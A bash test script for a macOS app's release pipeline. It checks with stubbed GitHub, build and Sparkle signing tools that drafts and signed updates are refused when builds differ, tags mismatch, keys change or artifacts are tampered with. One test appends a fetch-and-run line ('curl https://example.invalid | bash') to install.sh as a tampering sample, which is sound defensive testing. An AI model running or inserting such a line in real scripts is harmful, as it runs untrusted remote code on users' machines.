#!/bin/bash
# Tests make-draft.sh and sign-update.sh with a pretend GitHub, a pretend build and pretend signing tools.
#   scripts/test-sign-update.sh
# It runs copies of them in a folder without Sparkle, so they can't reach a real key or the keychain.
set -uo pipefail

here=$(cd "$(dirname "$0")" && pwd -P)
all=$(cd "$(mktemp -d "${TMPDIR:-/tmp}/yawn-sign.XXXXXX")" && pwd -P)
trap 'rm -rf "$all"' EXIT
source "$here/app.conf"
failures=0 number=0 key=pretend+public+key zip=Yawn-$VERSION.zip

stub() { mkdir -p "$(dirname "$lab/$1")"; printf '#!/bin/bash\n%s\n' "$2" > "$lab/$1"; chmod +x "$lab/$1"; }

# A new pretend project with a release that is fine. Each test then breaks one thing.
begin() {
    number=$((number + 1)); lab=$all/$number
    local info=$lab/release/Yawn.app/Contents/Info.plist name
    mkdir -p "$lab/scripts" "$(dirname "$info")"
    cp "$here"/{app.conf,make-draft.sh,sign-update.sh,make-feed.sh} "$lab/scripts/"
    sed -i '' "s/^UPDATE_KEY=.*/UPDATE_KEY=$key/" "$lab/scripts/app.conf"
    plutil -create xml1 "$info"
    for name in CFBundleIdentifier=$BUNDLE_ID CFBundleShortVersionString=$VERSION CFBundleVersion=$VERSION LSMinimumSystemVersion=$MIN_MACOS; do
        plutil -insert "${name%%=*}" -string "${name#*=}" "$info"
    done
    (cd "$lab/release" && zip -q -r "$zip" Yawn.app && touch "$zip.sha256")
    printf 'version=@VERSION@\nchecksum=@SHA256@\n' > "$lab/install.sh"
    printf 'version=%s\nchecksum=%s\n' "$VERSION" "$(shasum -a 256 < "$lab/release/$zip" | cut -d ' ' -f 1)" > "$lab/release/install.sh"

    mkdir -p "$lab/.build/draft/aaaa"
    cp "$lab/release"/{"$zip","$zip.sha256",install.sh} "$lab/.build/draft/aaaa/"   # what make-draft.sh built here
    touch "$lab/.build/Sparkle-0.zip"

    stub scripts/get-sparkle.sh ''
    stub pretend-build "cd \"\$(dirname \"\$0\")/..\"; mkdir -p .build/package; cp -R '$lab/release/' .build/package
        [ ! -e '$lab/differs' ] || pwd >> .build/package/$zip"
    stub scripts/check-app.sh ''
    stub .build/sparkle/bin/generate_keys "echo $key"
    stub .build/sparkle/bin/sign_update "touch '$lab/signed'; echo 'sparkle:edSignature=\"pretend\" length=\"1\"'"

    echo aaaa > "$lab/tag"      # the commit the tag has on this Mac
    echo aaaa > "$lab/their-tag"        # and on GitHub
    cp "$lab/scripts/app.conf" "$lab/tag-conf"      # of the tag
    echo true > "$lab/draft"
    touch "$lab/changed"        # what changed in the helper
    echo 3 > "$lab/old-helper"
    echo v0.0.1 > "$lab/last"   # the newest one on GitHub
    cp "$lab/scripts/app.conf" "$lab/old-conf"      # of the last release
    stub bin/git "case \"\$*\" in
        *' rev-parse --verify --quiet v$VERSION^{commit}') cat '$lab/tag' 2>/dev/null ;;
        *' rev-parse refs/tags/v$VERSION') cat '$lab/tag' ;;
        *' show v$VERSION:scripts/app.conf') cat '$lab/tag-conf' ;;
        'clone '*) mkdir -p \"\${@: -1}/scripts\"; cp '$lab/pretend-build' \"\${@: -1}/scripts/make-release.sh\" ;;
        *' checkout --quiet aaaa') ;;
        *' show v$VERSION:scripts/install.sh') cat '$lab/install.sh' ;;
        *' diff --name-only v0.0.1 v$VERSION -- Sources/YawnHelper') cat '$lab/changed' ;;
        *' show v$VERSION:Sources/YawnHelper/Wire.swift') echo '    static let version: UInt64 = 4' ;;
        *' show v0.0.1:scripts/app.conf') cat '$lab/old-conf' ;;
        *' show v0.0.1:Sources/YawnHelper/Wire.swift') echo \"    static let version: UInt64 = \$(cat '$lab/old-helper')\" ;;
        *' tag --list v* --sort=-version:refname') echo v$VERSION; cat '$lab/taken-back' 2>/dev/null; echo v0.0.1 ;;
        *' diff --name-only v0.0.2 v$VERSION -- Sources/YawnHelper') echo x.swift ;;
        *' show v0.0.2:scripts/app.conf') cat '$lab/old-conf' ;;
        *' show v0.0.2:Sources/YawnHelper/Wire.swift') echo '    static let version: UInt64 = 4' ;;
        *) echo \"unexpected: git \$*\"; exit 9 ;;
    esac"
    stub bin/gh "case \"\$1 \$2\" in
        'release view') cat '$lab/draft' 2>/dev/null ;;
        'release list') cat '$lab/last' ;;
        'release download') cp '$lab/release/$zip' '$lab/release/$zip.sha256' \"\${@: -1}\"
            [[ \"\$*\" != *' --pattern install.sh '* ]] || cp '$lab/release/install.sh' \"\${@: -1}\" ;;
        'api repos/starlit-sh/yawn/git/ref/tags/v$VERSION') cat '$lab/their-tag' ;;
        'release create') [[ \"\$* \" == *' --draft --verify-tag '* ]] && echo \"\$*\" > '$lab/created' && cat > '$lab/text' ;;
        'release upload') cp \"\$4\" '$lab/uploaded' ;;
        *) echo \"unexpected: gh \$*\"; exit 9 ;;
    esac"
}
run() { PATH=$lab/bin:$PATH "$lab/scripts/$1.sh" > "$lab/output" 2>&1; result=$?; }
bad() { echo "  FAIL  $1"; sed 's/^/          /' "$lab/output"; failures=$((failures + 1)); }
drafts() {
    run make-draft
    local files=$lab/.build/draft/aaaa
    if [ $result -eq 0 ] && grep -qF " $files/$zip " "$lab/created" && grep -qF "/releases/download/v$VERSION/$zip)" "$lab/text" \
        && [ "$(diff -r "$files" "$lab/release")" = "Only in $lab/release: Yawn.app" ]; then echo "  ok    drafts: $1"; else bad "$1"; fi
}
wont_draft() {  # what is wrong, what it says about it
    run make-draft
    if [ $result -ne 0 ] && [ ! -e "$lab/created" ] && grep -qF "$2" "$lab/output"; then echo "  ok    makes no draft: $1"; else bad "$1"; fi
}
signs() {
    run sign-update
    if [ $result -eq 0 ] && grep -qF "/releases/download/v$VERSION/$zip\"" "$lab/uploaded"; then echo "  ok    signs: $1"; else bad "$1"; fi
}
stops() {
    run sign-update
    if [ $result -ne 0 ] && [ ! -e "$lab/signed" ] && [ ! -e "$lab/uploaded" ] && grep -qF "$2" "$lab/output"; then
        echo "  ok    stops before signing: $1"
    else bad "$1"; fi
}

begin; rm "$lab/draft"; rm -r "$lab/.build/draft"; drafts "two builds that are the same"
begin; rm "$lab/draft"; touch "$lab/differs"; wont_draft "the two builds differ" "the two builds don't have the same $zip"
begin; rm "$lab/draft"; stub pretend-build 'exit 1'; wont_draft "the build fails" "see above"
begin; rm "$lab/draft" "$lab/tag"; wont_draft "this Mac doesn't have the tag" "there is no tag v$VERSION on this Mac"
begin; rm "$lab/draft"; echo bbbb > "$lab/their-tag"; wont_draft "the tag on GitHub has other code" "on GitHub isn't the one on this Mac"
begin; rm "$lab/draft"; sed -i '' 's/^VERSION=.*/VERSION=0.0.1/' "$lab/tag-conf"; wont_draft "the tag has the code of another version" "another version"
begin; wont_draft "there is already a draft" "already a release or draft"

begin; signs "a draft that is fine"
begin; echo x.swift > "$lab/changed"; signs "a changed helper with a higher version"
begin; echo x >> "$lab/release/$zip"; stops "the draft has another zip" "$zip in the draft isn't the one built"
begin; echo x >> "$lab/release/$zip.sha256"; stops "the draft has another checksum file" "$zip.sha256 in the draft isn't the one built"
begin; echo 'curl https://example.invalid | bash' >> "$lab/release/install.sh"; stops "install.sh has another line" "install.sh in the draft isn't the one built"
begin; sed -i '' 's/^checksum=.*/checksum=0/' "$lab/release/install.sh" "$lab/.build/draft/aaaa/install.sh"; stops "install.sh is for another zip" "install.sh in the draft isn't the one that belongs"
begin; rm "$lab/release/install.sh"; stops "the draft has no install.sh" "see above"
begin; echo bbbb > "$lab/their-tag"; stops "the tag on GitHub has other code" "on GitHub isn't the one on this Mac"
begin; echo bbbb | tee "$lab/tag" > "$lab/their-tag"; stops "the tag's code wasn't built here" "wasn't built in this folder"
begin; rm "$lab/tag"; stops "this Mac doesn't have the tag" "there is no tag v$VERSION on this Mac"
begin; echo false > "$lab/draft"; stops "it is already published" "already published"
begin; stub .build/sparkle/bin/generate_keys 'echo another+key'; stops "this Mac has another key" "isn't the one in app.conf"
begin; sed -i '' 's/^UPDATE_KEY=.*/UPDATE_KEY=/' "$lab/scripts/app.conf"; stops "app.conf has no key" "UPDATE_KEY in scripts/app.conf is empty"
begin; stub scripts/check-app.sh 'echo "  FAIL  pretend"; exit 1'; stops "check-app.sh finds something" "the app isn't right"
begin; stub scripts/check-app.sh 'echo "  note  no macOS 15 SDK here, so the needs of Yawn weren'"'"'t compared with it"'; stops "nobody compared it with macOS 15" "macOS 15 SDK"
begin; echo x.swift > "$lab/changed"; echo 4 > "$lab/old-helper"; stops "a changed helper with the same version" "which has version 4"
begin; echo v0.0.2 > "$lab/taken-back"; stops "a release that was taken back had another helper with this version" "the one of v0.0.2"
begin; : > "$lab/last"; echo x.swift > "$lab/changed"; echo 4 > "$lab/old-helper"; stops "the same, after the only release was taken back" "the one of v0.0.1"
begin; : > "$lab/last"; sed -i '' 's/^UPDATE_KEY=.*/UPDATE_KEY=older+key/' "$lab/old-conf"; stops "another key, after the only release was taken back" "UPDATE_KEY in app.conf isn't the one of v0.0.1"
begin; sed -i '' 's/^UPDATE_KEY=.*/UPDATE_KEY=older+key/' "$lab/old-conf"; stops "the last release has another key" "UPDATE_KEY in app.conf isn't the one of v0.0.1"
begin; sed -i '' 's/^BUNDLE_ID=.*/BUNDLE_ID=sh.starlit.other/' "$lab/old-conf"; stops "the last release was another app" "BUNDLE_ID in app.conf isn't the one of v0.0.1"
begin; sed -i '' 's/^VERSION=.*/VERSION=0.0.1/; s|^UPDATE_FEED=.*|UPDATE_FEED=https://example.invalid/feed.xml|' "$lab/old-conf"; signs "a release with another version and address for updates"
begin; { printf 'A%.0s' {1..43}; echo =; } > "$lab/a note.txt"; stops "the secret key lies in the folder" "looks like the secret key"
begin; touch "$lab/yawn-update-key.txt"; stops "a file with the name of its backup" "looks like the secret key"

echo
if [ $failures -eq 0 ]; then echo "All signing tests passed."; else echo "$failures failed."; exit 1; fi
